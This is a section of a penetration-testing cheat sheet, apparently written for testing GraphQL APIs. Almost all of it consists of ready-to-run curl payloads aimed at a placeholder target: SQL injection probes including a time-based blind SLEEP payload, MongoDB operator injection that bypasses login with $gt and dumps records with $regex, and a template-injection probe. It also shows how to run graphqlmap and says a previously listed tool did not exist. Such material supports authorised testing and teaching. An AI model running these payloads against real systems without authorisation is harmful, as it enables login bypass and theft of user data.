# 6. INJECTION VIA ARGUMENTS

## 6. INJECTION VIA ARGUMENTS

GraphQL arguments pass directly to resolvers. Resolvers often pass them to SQL/NoSQL queries without sanitization.

### SQL Injection

```bash
# Classic SQLi probe via search/filter args
curl -s -X POST https://target.com/graphql \
  -d '{"query":"{ users(search: \"admin'\''--\") { id email } }"}'

# Time-based blind SQLi
curl -s -X POST https://target.com/graphql \
  -d '{"query":"{ users(id: \"1 AND SLEEP(5)--\") { email } }"}'

# GraphQLmap — interactive REPL, drive it by hand (no batch mode).
# NB: the tool formerly listed here as "gqlmap" never existed; its upstream
# is a dead repo and the PyPI name is a third-party placeholder.
graphqlmap -u https://target.com/graphql --method POST \
  --headers '{"Authorization":"Bearer <token>"}'
# then at the "GraphQLmap >" prompt: dump_new, or a query with a SQLi payload
```

### NoSQL Injection (MongoDB common in GraphQL backends)

```bash
# MongoDB operator injection via JSON coercion
curl -s -X POST https://target.com/graphql \
  -H 'Content-Type: application/json' \
  -d '{"query":"{ login(username: {\"$gt\": \"\"}, password: {\"$gt\": \"\"}) { token } }"}'

# Regex bypass
curl -s -X POST https://target.com/graphql \
  -d '{"query":"{ users(filter: {email: {\"$regex\": \".*\"}}) { id email } }"}'
```

### SSTI via Template-Rendered Fields

```bash
# If description/bio fields render in templates
curl -s -X POST https://target.com/graphql \
  -d '{"query":"mutation { updateProfile(bio: \"{{7*7}}\") { bio } }"}'
```

---

